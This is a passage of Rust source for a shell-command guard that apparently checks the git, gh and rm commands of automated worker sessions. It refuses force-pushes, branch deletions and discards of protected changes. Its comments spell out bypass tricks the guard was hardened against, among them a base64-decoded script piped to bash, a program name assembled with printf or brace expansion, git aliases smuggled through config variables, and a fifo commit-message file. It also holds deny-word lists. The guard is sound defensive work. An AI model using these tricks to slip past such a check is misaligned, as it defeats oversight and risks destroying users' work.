        let after = &rest[open + 1..];
        match after.find('}') {
            Some(close) if after[..close].contains(',') || after[..close].contains("..") => {
                return true;
            }
            _ => rest = after,
        }
    }
    false
}

/// WI-5019 round 8: whether `pattern`, read as a shell glob (`*`, `?`,
/// `[…]`), might match `name`. A bracket class is taken to match any one
/// character, so the answer errs towards yes.
fn glob_may_match(pattern: &str, name: &str) -> bool {
    if !pattern.contains(['*', '?', '[']) {
        return false;
    }
    let mut tokens = Vec::new();
    let mut chars = pattern.chars();
    while let Some(c) = chars.next() {
        match c {
            '*' => tokens.push(None),
            '?' => tokens.push(Some(None)),
            '[' => {
                for c in chars.by_ref() {
                    if c == ']' {
                        break;
                    }
                }
                tokens.push(Some(None));
            }
            c => tokens.push(Some(Some(c))),
        }
    }
    fn go(tokens: &[Option<Option<char>>], name: &[char]) -> bool {
        match tokens.split_first() {
            None => name.is_empty(),
            Some((None, rest)) => (0..=name.len()).any(|k| go(rest, &name[k..])),
            Some((Some(want), rest)) => name
                .split_first()
                .is_some_and(|(c, tail)| want.is_none_or(|w| w == *c) && go(rest, tail)),
        }
    }
    let name: Vec<char> = name.chars().collect();
    go(&tokens, &name)
}

/// WI-5019 (batch 244 B1): a worker line the shell may rewrite before git
/// sees it. Fail closed, never emulate the shell: when the line runs git or
/// mentions push, an `eval`, `alias`, `source`/`.` or a function definition
/// is refused, and so is a git call whose subcommand is not a plain word or
/// whose push arguments hold an expansion, a glob or braces.
fn shell_rewrites_git(command: &str, git_line_present: bool) -> Option<&'static str> {
    let tokens: Vec<&str> = command
        .split(|c: char| c.is_whitespace() || ";&|()".contains(c))
        .map(|t| t.trim_matches(['\'', '"']))
        .filter(|t| !t.is_empty())
        .collect();
    let git = git_line_present || tokens.iter().any(|t| base(t) == "git");
    if !git && !command.contains("push") {
        return None;
    }
    if command.contains("()")
        || tokens
            .iter()
            .any(|t| matches!(*t, "eval" | "alias" | "source" | "." | "function"))
    {
        return Some("eval, alias, source or a function definition");
    }
    let plain = |w: &str| {
        !w.is_empty()
            && w.chars()
                .all(|c| c.is_ascii_alphanumeric() || "._-".contains(c))
    };
    let computed = |w: &str| w.contains(['$', '`', '*', '?', '[', '{']);
    for simple in worker_commands(command) {
        let words: Vec<&str> = simple.split_whitespace().collect();
        let Some(at) = words
            .iter()
            .position(|w| base(w.trim_matches(['\'', '"'])) == "git")
        else {
            continue;
        };
        let wrapped = words[..at].iter().all(|w| {
            is_assignment(w)
                || w.starts_with('-')
                || matches!(
                    *w,
                    "env" | "sudo" | "command" | "exec" | "nice" | "time" | "!"
                )
        });
        if !wrapped {
            continue;
        }
        let mut i = at + 1;
        while let Some(w) = words.get(i) {
            if *w == "--" {
                i += 1;
                break;
            }
            if !w.starts_with('-') {
                break;
            }
            if GIT_GLOBAL_SEPARATE_VALUE.contains(w) {
                i += 1;
            }
            i += 1;
        }
        let Some(sub) = words.get(i) else { continue };
        if !plain(sub) {
            return Some("the git subcommand is computed");
        }
        if *sub == "push" && words[i + 1..].iter().any(|w| computed(w)) {
            return Some("a push argument is computed");
        }
    }
    None
}

/// One simple command split into the words the program receives, the way the
/// shell splits it: quotes and backslashes removed, unquoted redirections
/// (`2>&1`, `>x`, `&>x`, `2> 'a b'`, `<x`) and their targets dropped, and a
/// `#` comment ignored. Anything the shell would compute or that this does
/// not read unambiguously (an expansion, a glob, braces, a heredoc, a
/// control operator, an open quote) is an error (WI-5019).
fn strict_shell_words(simple: &str) -> Result<Vec<String>, &'static str> {
    let chars: Vec<char> = simple.chars().collect();
    let mut i = 0;
    let mut out = Vec::new();
    loop {
        while i < chars.len() && chars[i].is_whitespace() {
            i += 1;
        }
        if i >= chars.len() || chars[i] == '#' {
            return Ok(out);
        }
        let mut j = i;
        while j < chars.len() && chars[j].is_ascii_digit() {
            j += 1;
        }
        let at = |k: usize| chars.get(k).copied();
        let redirect = match (at(j), at(j + 1)) {
            (Some('<' | '>'), _) => true,
            (Some('&'), Some('>')) if j == i => true,
            _ => false,
        };
        if redirect {
            let rest: String = chars[j..].iter().take(3).collect();
            if rest.starts_with("<<") && !rest.starts_with("<<<") {
                return Err("a heredoc");
            }
            let op = ["&>>", "<<<", "&>", ">>", ">|", ">&", "<&", "<>", ">", "<"]
                .iter()
                .find(|op| rest.starts_with(**op))
                .ok_or("a redirection")?;
            i = j + op.len();
            while i < chars.len() && chars[i].is_whitespace() {
                i += 1;
            }
            if i >= chars.len() || "<>&#".contains(chars[i]) {
                return Err("a redirection without a target");
            }
            strict_word(&chars, &mut i)?;
            continue;
        }
        out.push(strict_word(&chars, &mut i)?);
    }
}

/// One shell word from `chars` at `i`, up to unquoted whitespace or an
/// unquoted `<`/`>`, with its quoting removed. See [`strict_shell_words`].
fn strict_word(chars: &[char], i: &mut usize) -> Result<String, &'static str> {
    let mut word = String::new();
    let start = *i;
    while let Some(&c) = chars.get(*i) {
        match c {
            c if c.is_whitespace() => break,
            '<' | '>' => break,
            '\'' => {
                *i += 1;
                loop {
                    match chars.get(*i) {
                        None => return Err("an unclosed quote"),
                        Some('\'') => break,
                        Some(&q) => word.push(q),
                    }
                    *i += 1;
                }
            }
            '"' => {
                *i += 1;
                loop {
                    match chars.get(*i) {
                        None => return Err("an unclosed quote"),
                        Some('"') => break,
                        Some('$') => strict_parameter(chars, i, &mut word, true)?,
                        Some('`') => return Err("an expansion"),
                        Some('\\') => match chars.get(*i + 1) {
                            Some(&e @ ('"' | '\\' | '$' | '`')) => {
                                word.push(e);
                                *i += 1;
                            }
                            Some('\n') => *i += 1,
                            _ => word.push('\\'),
                        },
                        Some(&q) => word.push(q),
                    }
                    *i += 1;
                }
            }
            '\\' => match chars.get(*i + 1) {
                None => return Err("a trailing backslash"),
                Some('\n') => *i += 1,
                Some(&e) => {
                    word.push(e);
                    *i += 1;
                }
            },
            '$' => strict_parameter(chars, i, &mut word, false)?,
            '`' => return Err("an expansion"),
            '*' | '?' | '[' | ']' | '{' | '}' => return Err("a glob or brace expansion"),
            '~' if *i == start => return Err("a tilde expansion"),
            '&' | '|' | ';' | '(' | ')' => return Err("a control operator"),
            c => word.push(c),
        }
        *i += 1;
    }
    Ok(word)
}

/// A parameter expansion at `chars[*i]` (`$`): only a plain `$NAME` or
/// `${NAME}`, and outside double quotes only `HOME` or `PWD`, which hold one
/// path and are not split into several words. The word gets an opaque marker
/// (`\0$NAME`) that matches no branch pattern, so a refspec built from it is
/// refused while a `-C $HOME/x` directory is merely unknown. `*i` is left on
/// the expansion's last character.
fn strict_parameter(
    chars: &[char],
    i: &mut usize,
    word: &mut String,
    quoted: bool,
) -> Result<(), &'static str> {
    let braced = chars.get(*i + 1) == Some(&'{');
    let mut k = *i + 1 + usize::from(braced);
    let name_start = k;
    while chars
        .get(k)
        .is_some_and(|c| c.is_ascii_alphanumeric() || *c == '_')
    {
        k += 1;
    }
    let name: String = chars[name_start..k].iter().collect();
    if name.is_empty() || name.starts_with(|c: char| c.is_ascii_digit()) {
        return Err("an expansion");
    }
    if braced {
        if chars.get(k) != Some(&'}') {
            return Err("an expansion");
        }
        k += 1;
    }
    if !quoted && !matches!(name.as_str(), "HOME" | "PWD") {
        return Err("an unquoted expansion");
    }
    word.push('\0');
    word.push('$');
    word.push_str(&name);
    *i = k - 1;
    Ok(())
}

/// The branch the current branch's upstream names on its remote
/// (`branch.<name>.merge`), without `refs/heads/`.
fn upstream_branch(dir: &Path, branch: &str) -> Option<String> {
    let key = format!("branch.{branch}.merge");
    git_line(dir, &["config", "--get", &key]).map(|merge| {
        merge
            .strip_prefix("refs/heads/")
            .unwrap_or(&merge)
            .to_string()
    })
}

/// The remote a push with no refspec goes to, as git picks it: the branch's
/// `pushRemote`, then `remote.pushDefault`, then the branch's remote, then
/// `origin`. A named remote wins. `None` when the push names a URL, which
/// has no configured refspecs or mirror.
fn push_remote(dir: &Path, current: Option<&str>, named: Option<&str>) -> Option<String> {
    if let Some(named) = named {
        let is_url = named.contains("://") || named.contains(':') || named.starts_with(['/', '.']);
        return (!is_url).then(|| named.to_string());
    }
    if let Some(branch) = current {
        let key = format!("branch.{branch}.pushremote");
        if let Some(remote) = git_line(dir, &["config", "--get", &key]) {
            return Some(remote);
        }
    }
    if let Some(remote) = git_line(dir, &["config", "--get", "remote.pushDefault"]) {
        return Some(remote);
    }
    if let Some(branch) = current {
        let key = format!("branch.{branch}.remote");
        if let Some(remote) = git_line(dir, &["config", "--get", &key]) {
            return Some(remote);
        }
    }
    Some("origin".to_string())
}

/// Whether `remote.<name>.mirror` makes a push a mirror. The fetch-only and
/// false spellings do not; any other value does.
fn config_mirror(dir: &Path, remote: &str) -> bool {
    let key = format!("remote.{remote}.mirror");
    git_line(dir, &["config", "--get", &key]).is_some_and(|value| {
        !matches!(
            value.to_ascii_lowercase().as_str(),
            "fetch" | "false" | "no" | "off" | "0"
        )
    })
}

/// The lines `git -C dir <args>` prints, empty when it prints none.
fn git_lines(dir: &Path, args: &[&str]) -> Vec<String> {
    git_output(dir, args, BRANCH_LOOKUP_TIMEOUT)
        .map(|out| {
            out.lines()
                .map(str::trim)
                .filter(|l| !l.is_empty())
                .map(str::to_string)
                .collect()
        })
        .unwrap_or_default()
}

/// Whether a worker may send one refspec as pushed: no force (`+`), no
/// deletion (`:dst`), and a destination that is its own branch. `HEAD` and
/// `@` name the current branch.
fn worker_refspec(
    refspec: &str,
    current: Option<&str>,
    pattern: &str,
    policy: &SessionPolicy,
) -> Option<String> {
    if refspec.starts_with('+') {
        return Some("refusing: a worker may not force-push".to_string());
    }
    if refspec.starts_with(':') || refspec.ends_with(':') {
        return Some("refusing: a worker may not delete a remote branch".to_string());
    }
    let named = refspec.split_once(':').map_or(refspec, |(_, dst)| dst);
    let named = named.strip_prefix("refs/heads/").unwrap_or(named);
    if named == "HEAD" || named == "@" {
        return match current {
            Some(branch) => worker_ref(branch, pattern, policy),
            None => Some(format!(
                "refusing: a worker pushes only its own branch (pattern {pattern}), and the current branch is unknown"
            )),
        };
    }
    worker_ref(named, pattern, policy)
}

/// Whether a worker may push to `branch`: never a landing branch, and only a
/// name the branch pattern matches. A pattern that does not compile refuses
/// everything rather than passing it.
fn worker_ref(branch: &str, pattern: &str, policy: &SessionPolicy) -> Option<String> {
    if policy.landing_mains.iter().any(|main| main == branch) {
        return Some(format!(
            "refusing: a worker may not push to a landing branch (pattern {pattern})"
        ));
    }
    let Ok(re) = Regex::new(pattern) else {
        return Some(format!(
            "refusing: the branch pattern {pattern} does not compile"
        ));
    };
    if re.is_match(branch) {
        return None;
    }
    Some(format!(
        "refusing: a worker pushes only its own branch (pattern {pattern})"
    ))
}

/// The `gh pr <verb>` verb, when this is a pull-request subcommand. Global
/// flags in front of the subcommand are skipped, so `gh -R o/r pr merge` is
/// still a merge.
/// gh flags (global, or persistent on `pr`) that take a value as the next
/// word when not written `--flag=value`.
const GH_VALUE_FLAGS: &[&str] = &["-R", "--repo", "--hostname"];

/// The next positional word of a gh argv, skipping flags and the values of
/// value-taking flags (`-R x`, `--repo x`; `--repo=x` is one word). A `--`
/// makes the following word positional.
fn gh_positional<'a, I: Iterator<Item = &'a str>>(args: &mut I) -> Option<&'a str> {
    while let Some(arg) = args.next() {
        if arg == "--" {
            return args.next();
        }
        if GH_VALUE_FLAGS.contains(&arg) {
            args.next();
            continue;
        }
        if arg.starts_with('-') {
            continue;
        }
        return Some(arg);
    }
    None
}

/// The `gh pr` verb of a gh argv (`gh [flags] pr [flags] <verb>`), with
/// `new`, gh's built-in alias, normalised to `create` (WI-1327).
fn gh_pr(words: &[String]) -> Option<&str> {
    let mut args = words.iter().map(String::as_str).skip(1);
    if gh_positional(&mut args)? != "pr" {
        return None;
    }
    gh_positional(&mut args).map(|verb| if verb == "new" { "create" } else { verb })
}

/// The path a `git commit` reads its message from, when it uses `-F`.
fn commit_message_file(words: &[String]) -> Option<PathBuf> {
    if git_subcommand(words).as_deref() != Some("commit") {
        return None;
    }
    let args = git_args(words);
    let mut rest = args.iter().skip(1);
    while let Some(arg) = rest.next() {
        if let Some(path) = arg.strip_prefix("--file=") {
            return Some(PathBuf::from(path));
        }
        if arg == "-F" || arg == "--file" {
            return rest.next().map(PathBuf::from);
        }
    }
    None
}

/// Read at most [`MESSAGE_FILE_LIMIT`] of `file` and test it.
///
/// Only a regular file is opened, and it is opened `O_NONBLOCK`: a fifo
/// (`mkfifo m; git commit -F m`) or a device would otherwise block the engine
/// forever. A symlink is not followed. A file that cannot be read is not a
/// match: the commit will fail on its own, and a missing file is not the text
/// the rule exists to catch.
fn file_matches(re: &Regex, file: &Path, cwd: &Path) -> bool {
    let path = if file.is_absolute() {
        file.to_path_buf()
    } else {
        cwd.join(file)
    };
    let Ok(meta) = std::fs::symlink_metadata(&path) else {
        return false;
    };
    if !meta.file_type().is_file() {
        return false;
    }
    let mut options = std::fs::File::options();
    options.read(true);
    // `O_NONBLOCK` so a file that is not a regular file despite the metadata
    // check — a race between the stat and the open — cannot stall the read.
    std::os::unix::fs::OpenOptionsExt::custom_flags(&mut options, libc::O_NONBLOCK);
    let Ok(mut f) = options.open(path) else {
        return false;
    };
    let mut buf = vec![0_u8; MESSAGE_FILE_LIMIT as usize];
    let Ok(n) = f.read(&mut buf) else {
        return false;
    };
    let Ok(text) = std::str::from_utf8(&buf[..n]) else {
        return false;
    };
    re.is_match(text)
}

/// The directory git runs in: `cwd`, unless the command points elsewhere with
/// `-C`, `--git-dir` or `--work-tree`.
fn git_dir(words: &[String], cwd: &Path) -> PathBuf {
    let mut dir = cwd.to_path_buf();
    let (mut git_d, mut work_t): (Option<PathBuf>, Option<PathBuf>) = (None, None);
    let mut dash_c = false;
    let mut conflict = false;
    let mut args = words.iter().skip(1);
    while let Some(arg) = args.next() {
        // `-c key=value` and `--config-env name=var` take a value, which
        // is not the subcommand: `git -c x=y -C <dir> commit` runs in dir.
        if arg == "-c" || arg == "--config-env" {
            args.next();
            continue;
        }
        if let Some(path) = arg.strip_prefix("-C") {
            let path = if path.is_empty() {
                args.next().map(String::as_str).unwrap_or("")
            } else {
                path
            };
            dir = resolve_dir(path, cwd);
            dash_c = true;
        } else if arg == "--git-dir" || arg == "--work-tree" {
            let value = args.next().map(String::as_str).unwrap_or("");
            let slot = if arg == "--git-dir" {
                &mut git_d
            } else {
                &mut work_t
            };
            let resolved = resolve_dir(value, cwd);
            conflict |= slot.as_ref().is_some_and(|prev| *prev != resolved);
            *slot = Some(resolved);
        } else if let Some(value) = arg.strip_prefix("--git-dir=") {
            let resolved = resolve_dir(value, cwd);
            conflict |= git_d.as_ref().is_some_and(|prev| *prev != resolved);
            git_d = Some(resolved);
        } else if let Some(value) = arg.strip_prefix("--work-tree=") {
            let resolved = resolve_dir(value, cwd);
            conflict |= work_t.as_ref().is_some_and(|prev| *prev != resolved);
            work_t = Some(resolved);
        } else if GIT_GLOBAL_SEPARATE_VALUE.contains(&arg.as_str()) {
            // `--namespace x`: the value is not the subcommand (WI-5019).
            args.next();
        } else if !arg.starts_with('-') {
            break;
        }
    }
    match (git_d, work_t) {
        (None, None) => dir,
        // Both named, or one beside `-C`: they may not name different places.
        // A work tree with its own git directory (`<d>` or `<d>/.git`).
        (Some(g), Some(w)) if (g == w || g == w.join(".git")) && !conflict && !dash_c => g,
        (Some(d), None) if !conflict && !dash_c => d,
        // A lone `--work-tree` only sets the checkout: git still finds the
        // repository (and its HEAD) from the cwd, so it names no directory.
        (None, Some(_)) if !conflict && !dash_c => dir,
        _ => cwd.join("\0unresolved"),
    }
}

/// An absolute directory stands on its own; a relative one is relative to the
/// session's cwd, not to whatever directory the previous flag named.
fn resolve_dir(path: &str, cwd: &Path) -> PathBuf {
    // A leading `$PWD` / `${PWD}` is the directory the command runs in.
    let rest = path
        .strip_prefix("${PWD}")
        .or_else(|| path.strip_prefix("$PWD"))
        .filter(|rest| rest.is_empty() || rest.starts_with('/'));
    if let Some(rest) = rest {
        return cwd.join(rest.trim_start_matches('/'));
    }
    let path = PathBuf::from(path);
    if path.is_absolute() {
        path
    } else {
        cwd.join(path)
    }
}

/// `git rev-parse --abbrev-ref HEAD` in `dir`. `None` when there is no
/// repository, no git, or the lookup does not return within
/// [`BRANCH_LOOKUP_TIMEOUT`]: a rule that needs the branch then does not fire,
/// and the test that needs it to fire gives a directory with a HEAD.
fn current_branch(dir: &Path) -> Option<String> {
    let branch = git_line(dir, &["rev-parse", "--abbrev-ref", "HEAD"])?;
    (branch != "HEAD").then_some(branch)
}

/// The worktree toplevel `git rev-parse --show-toplevel` names for `dir`,
/// canonicalised. Never `--git-common-dir`: a linked worktree is its own
/// repo here, not the checkout it was cut from. `None` when the lookup fails
/// or times out — "unknown repo".
fn toplevel(dir: &Path) -> Option<PathBuf> {
    let top = git_line(dir, &["rev-parse", "--show-toplevel"])?;
    Some(canonical(Path::new(&top)))
}

/// What `git -C dir <args>` prints, trimmed, bounded by
/// [`BRANCH_LOOKUP_TIMEOUT`]. `None` on failure, empty output or timeout.
fn git_line(dir: &Path, args: &[&str]) -> Option<String> {
    let out = git_output(dir, args, BRANCH_LOOKUP_TIMEOUT)?;
    let line = out.trim();
    (!line.is_empty()).then(|| line.to_string())
}

/// What `git -C dir <args>` prints, or `None` when it fails or does not
/// return within `timeout`. Stdout is drained while git runs, so a large
/// answer cannot fill the pipe and stall it into the timeout.
fn git_output(dir: &Path, args: &[&str], timeout: Duration) -> Option<String> {
    let mut child = std::process::Command::new("git")
        .args(["--no-optional-locks", "-C"])
        .arg(dir)
        .args(args)
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::null())
        .spawn()
        .ok()?;
    let mut stdout = child.stdout.take()?;
    let reader = std::thread::spawn(move || {
        let mut buf = Vec::new();
        stdout.read_to_end(&mut buf).map(|_| buf)
    });
    let started = Instant::now();
    loop {
        match child.try_wait() {
            Ok(Some(status)) => {
                let buf = reader.join().ok()?.ok()?;
                return status
                    .success()
                    .then(|| String::from_utf8_lossy(&buf).into_owned());
            }
            Ok(None) if started.elapsed() < timeout => {
                std::thread::sleep(Duration::from_millis(20));
            }
            _ => {
                let _ = child.kill();
                let _ = child.wait();
                return None;
            }
        }
    }
}

/// `policy` with the session's workspace block (WI-1324) filled in for the
/// discard and protected-checkout rules (WI-1326): its kind, its toplevel and
/// the paths already dirty in it when the session first started. The engine
/// captures that block before the child runs, and a wake passes the record's
/// copy, so the session's own edits never become its baseline. With no
/// block (a session from before WI-1324, or a cwd outside any repository)
/// the policy is returned as it is, and [`settle`] fills it in at the
/// session's first checked command instead (WI-4056).
pub fn with_workspace(
    policy: Option<SessionPolicy>,
    workspace: Option<&vogt_engine_contract::Workspace>,
) -> Option<SessionPolicy> {
    let Some(ws) = workspace else {
        return policy;
    };
    let mut policy = policy.unwrap_or_default();
    policy.workspace_kind = Some(ws.kind.as_str().to_string());
    let mut baseline = ws.baseline_dirty.clone();
    baseline.sort();
    baseline.dedup();
    policy.discard_baseline = baseline;
    policy.workspace_path = Some(ws.path.clone());
    Some(policy)
}

/// Whether `policy` already says what the discard guard judges a session
/// by: a workspace block (its kind is set), or the record that the session
/// started outside any repository (`discard_live_changes`). A session with
/// neither — a record from before WI-1324, or one started before WI-4056 in
/// a directory that was not a repository — is settled by [`settle`] at its
/// first checked command.
pub fn settled(policy: Option<&SessionPolicy>) -> bool {
    policy.is_some_and(|p| p.workspace_kind.is_some() || p.discard_live_changes)
}

/// `policy` settled for a session that has no workspace block (WI-4056),
/// from the session's own directory `cwd` at its first checked command. When
/// `cwd` is in a git repository, that tree and the paths already dirty in it
/// now become the session's workspace and baseline, exactly as a block taken
/// at start would be; the session's edits before its first git, gh or rm
/// command are rare and are then counted as pre-existing, which only ever
/// refuses more. Otherwise the session has no tree of its own, and the
/// discard guard judges every repository by its changes at the time each
/// command runs (`discard_live_changes`).
///
/// `None` when `cwd` is not a directory here: a pod session's directory is
/// on the pod's filesystem, not the engine's, and nothing here can read it.
pub fn settle(policy: Option<SessionPolicy>, cwd: &Path) -> Option<SessionPolicy> {
    if !cwd.is_dir() {
        return None;
    }
    Some(match crate::git::capture_workspace(cwd, None) {
        Some(ws) => with_workspace(policy, Some(&ws)).unwrap_or_default(),
        None => {
            let mut policy = policy.unwrap_or_default();
            policy.discard_live_changes = true;
            policy
        }
    })
}

/// How deep `bash -c`, `eval`, `xargs` and `$(…)` payloads are followed.
/// Past it the line counts as one this check cannot read.
const MAX_DEPTH: usize = 4;

/// One git invocation on the line, with the directory it runs in as far as
/// it can be read. A plain `rm` (or `unlink`) is one too, with `rm` set and
/// `words` holding only the paths it deletes.
#[derive(Debug, Clone)]
struct GitCall {
    words: Vec<String>,
    /// The session cwd, or the target of a literal `cd` earlier on the line
    /// (inside a `( … )` subshell, only until it closes).
    cwd: PathBuf,
    /// The paths the command names cannot be read: a `cd`, `eval` or `xargs`
    /// before it, an expansion in it, or git pointed elsewhere by
    /// `--git-dir`, `--work-tree`, `GIT_DIR` or `core.worktree`. The discard
    /// guard then counts every protected path as reached.
    unreadable: bool,
    /// The repo git runs against cannot be read from the directory: the line
    /// sets `GIT_DIR`, `GIT_WORK_TREE`, `--git-dir`, `--work-tree` or
    /// `core.worktree`, or `-C` names an expansion. The protected-checkout
    /// rule refuses a write it cannot place.
    redirected: bool,
    /// A plain `rm`/`unlink`: `words` are the paths, each resolved on its own,
    /// and `redirected` means a `cd` ran first (relative paths unreadable).
    rm: bool,
    /// The subcommand may be an alias this reading cannot see (WI-4001
    /// bypass 4): `-c alias.<sub>=…`, `--config-env=alias.<sub>=…`, an
    /// `include.path`, `GIT_CONFIG_*` on the line, or a `git config` that
    /// sets an alias. Its verb is then unknown: it may discard or write.
    aliased: bool,
}

/// What the line does, as far as this reading can tell.
#[derive(Debug, Default, Clone)]
struct Calls {
    calls: Vec<GitCall>,
    /// Text this reading could not parse with certainty: an unbalanced quote
    /// or paren, a `case`, a function definition, an `alias`, a variable as
    /// the program, a shell reading its script from stdin, `env -C`/`-S`, or
    /// nesting past [`MAX_DEPTH`]. A git or rm word in it may be a call the
    /// walker never saw.
    opaque: Vec<String>,
    /// A shell reads its script from somewhere other than the line: stdin
    /// (`… | bash`, `bash <<< …`, `bash /dev/stdin`) or a process
    /// substitution (`bash <(…)`, `source <(…)`). What it runs is not on
    /// the line as words.
    blind: bool,
    /// A program is a variable or holds one (`$R a.txt`, `${R}m`, `eval
    /// "$CMD"`, `bash -c "$CMD"`): what it runs is decided when the line
    /// runs, from text that can be spelled any way at all.
    dynamic: bool,
    /// The whole line, for the verbs an opaque part may act on later in it
    /// (`alias g='git -C x'; g commit`).
    line: String,
    /// A command writes into `.git/config` or `.git/hooks/`, whose contents
    /// later git calls run.
    git_internals: bool,
}

impl Calls {
    /// The discard guard counts the line as reaching every baseline path
    /// when a program is a variable or a command substitution (whatever it
    /// holds; only `eval "$(ssh-agent -s)"` is read as safe); when a shell
    /// runs a script that is not on the line (stdin, a heredoc, `<(…)`),
    /// whatever else the line names, since `echo … | base64 -d | bash`
    /// spells its script in no word (WI-4001 bypass 2); or when an opaque
    /// part names git, rm or a deleting verb.
    fn blind_discard(&self) -> bool {
        self.dynamic || self.blind || self.opaque.iter().any(|text| mentions(text, DISCARD_WORDS))
    }

    /// An opaque part names git or a git write verb (or a shell reads a
    /// piped script) on a line that names both: the protected-checkout rule cannot
    /// place it, so it refuses.
    fn blind_write(&self) -> bool {
        (self.blind
            || self
                .opaque
                .iter()
                .any(|text| mentions(text, &["git"]) || mentions(text, GIT_WRITE_WORDS)))
            && mentions(&self.line, &["git"])
            && mentions(&self.line, GIT_WRITE_WORDS)
    }
}

/// Words that make an opaque part a possible discard: the programs that
/// delete or overwrite, and git's discarding verbs (for `$GIT checkout …`).
const DISCARD_WORDS: &[&str] = &[
    "git", "rm", "mv", "unlink", "shred", "truncate", "checkout", "restore", "reset", "clean",
    "stash", "switch",
];

/// Git subcommands [`git_write`] counts as writes, as words.
const GIT_WRITE_WORDS: &[&str] = &[
    "commit",
    "push",
    "merge",
    "rebase",
    "reset",
    "checkout",
    "switch",
    "restore",
    "clean",
    "stash",
    "add",
    "rm",
    "mv",
    "cherry-pick",
    "revert",
    "am",
    "branch",
    "worktree",
];

/// Whether `text`, lowercased and its quotes and backslashes removed (so
/// `g""it` and `GIT` are `git`), contains one of `words` as a whole word.
fn mentions(text: &str, words: &[&str]) -> bool {
    let joined = text.replace("\\\n", "");
    // As typed, with `$'…'` decoded, and with every backslash escape decoded
    // (what `printf '\x72m'` or `echo -e` prints).
    let unescaped = unescape(&mut joined.chars().peekable(), false);
    [ansi_c_decoded(&joined), unescaped].iter().any(|spelling| {
        spelling
            .chars()
            .filter(|c| !matches!(c, '\'' | '"' | '\\'))
            .collect::<String>()
            .to_ascii_lowercase()
            .split(|c: char| !(c.is_ascii_alphanumeric() || c == '_' || c == '-'))
            .any(|w| words.contains(&w))
    })
}

/// Every git invocation and `rm` in `command`, following subshells, groups,
/// compound-command bodies, `$(…)`/backtick/process substitutions, `sh -c`
/// payloads, `eval`, `xargs` and `cd` the conservative way gitguard does:
/// whatever moves the shell or hides the paths makes the paths after it
/// unreadable, and whatever cannot be parsed is recorded as opaque.
fn git_calls(command: &str, cwd: &Path) -> Calls {
    let moved = [
        "GIT_DIR",
        "GIT_WORK_TREE",
        "GIT_INDEX_FILE",
        "GIT_COMMON_DIR",
        "CDPATH",
    ]
    .iter()
    .any(|v| command.contains(v))
        || command.to_ascii_lowercase().contains("core.worktree");
    let redirected = [
        "GIT_DIR=",
        "GIT_WORK_TREE=",
        "GIT_COMMON_DIR=",
        "export GIT_",
    ]
    .iter()
    .any(|v| command.contains(v))
        || command.to_ascii_lowercase().contains("core.worktree");
    // The environment hands git configuration (`GIT_CONFIG_COUNT`, …): any
    // subcommand may be an alias. The words are read too ([`env_command`]);
    // this catches a name the walker never sees as a word.
    let configured = [
        "GIT_CONFIG_COUNT",
        "GIT_CONFIG_KEY_",
        "GIT_CONFIG_PARAMETERS",
        "GIT_CONFIG=",
        "GIT_CONFIG_GLOBAL",
        "GIT_CONFIG_SYSTEM",
    ]
    .iter()
    .any(|v| command.contains(v));
    let mut walker = Walker {
        moved: redirected,
        configured,
        env_command: false,
        out: Calls {
            line: command.to_string(),
            ..Calls::default()
        },
    };
    walker.walk(command, cwd, moved, 0);
    if walker.env_command {
        // A command handed through the environment runs in every git call
        // on the line, before or after the assignment in the text.
        for call in walker.out.calls.iter_mut().filter(|c| !c.rm) {
            call.aliased = true;
        }
    }
    walker.out
}

struct Walker {
    /// The line points git elsewhere (see [`GitCall::redirected`]).
    moved: bool,
    /// The line hands git configuration through the environment
    /// (`GIT_CONFIG_COUNT`/`_KEY_n`, `GIT_CONFIG_PARAMETERS`, `GIT_CONFIG`,
    /// `GIT_CONFIG_GLOBAL`/`_SYSTEM`): any subcommand may be an alias.
    configured: bool,
    /// A simple command hands git a command through the environment
    /// ([`env_command`]): every git call on the line may run it.
    env_command: bool,
    out: Calls,
}

impl Walker {
    fn walk(&mut self, command: &str, cwd: &Path, unreadable: bool, depth: usize) {
        if depth > MAX_DEPTH {
            self.out.opaque.push(command.to_string());
            return;
        }
        let (pieces, opaque) = lex(command);
        if opaque {
            self.out.opaque.push(command.to_string());
        }
        self.pieces(&pieces, cwd, unreadable, depth);
    }

    fn pieces(&mut self, pieces: &[Piece], cwd: &Path, unreadable: bool, depth: usize) {
        let state = State {
            dir: cwd.to_path_buf(),
            unreadable,
            cd: false,
            lost: false,
        };
        self.pieces_from(pieces, state, depth);
    }

    fn pieces_from(&mut self, pieces: &[Piece], mut state: State, depth: usize) {
        if depth > MAX_DEPTH {
            self.out.opaque.push(flatten(pieces).join("\n"));
            return;
        }
        // A `( … )` subshell's cd does not outlive it.
        let mut saved: Vec<State> = Vec::new();
        // The substitutions in the simple command being read: the lexer
        // emits them just before the command that holds them.
        let mut subs: Vec<&[Piece]> = Vec::new();
        for piece in pieces {
            match piece {
                Piece::Open => {
                    subs.clear();
                    saved.push(state.clone());
                }
                Piece::Close => {
                    subs.clear();
                    if let Some(outer) = saved.pop() {
                        state = outer;
                    }
                }
                // A substitution runs in a subshell from the same directory.
                Piece::Sub(inner) => {
                    subs.push(inner);
                    self.pieces_from(inner, state.clone(), depth + 1);
                }
                Piece::Cmd(simple) => {
                    self.simple(simple, &mut state, depth, &subs);
                    subs.clear();
                }
            }
        }
    }

    fn simple(&mut self, simple: &str, state: &mut State, depth: usize, subs: &[&[Piece]]) {
        let (words, wrapped_opaque, assigns) = command_words_assigning(simple);
        if wrapped_opaque {
            self.out.opaque.push(simple.to_string());
        }
        let Some(first) = words.first() else {
            return;
        };
        let single = words.len() == 1 && is_assignment(first);
        if single {
            self.env_command |= env_command(&[], std::slice::from_ref(first));
        } else {
            self.env_command |= env_command(&words, &assigns);
        }
        if writes_git_internals(&shell_words(simple)) {
            self.out.git_internals = true;
        }
        if single {
            // `X=$(…)` runs nothing itself; its substitution is walked as a
            // piece of its own.
            return;
        }
        let home = home_program(first);
        let first = home.as_ref().unwrap_or(first);
        if brace_expands(first) {
            // `{rm,a.txt}`, `{git,restore,a.txt}`, `{r,}m a.txt`: brace
            // expansion spells the program (and its arguments) out of
            // pieces this reading does not join (WI-4001 bypass 3).
            self.out.opaque.push(simple.to_string());
            self.out.dynamic = true;
            return;
        }
        if first.contains(['$', '`']) {
            // The program is an expansion (`$GIT checkout …`, `${R}m`, the
            // `$CMD` an `eval`/`sh -c` payload holds, or a command
            // substitution, which the lexer leaves as a lone `$`): what it
            // runs is not on the line. `$(printf %s%s r m) a.txt` prints its
            // program out of pieces no word names (WI-4001 bypass 1).
            self.out.opaque.push(simple.to_string());
            self.out.dynamic = true;
            return;
        }
        match base(first) {
            "alias" | "function" | "case" | "coproc" => {
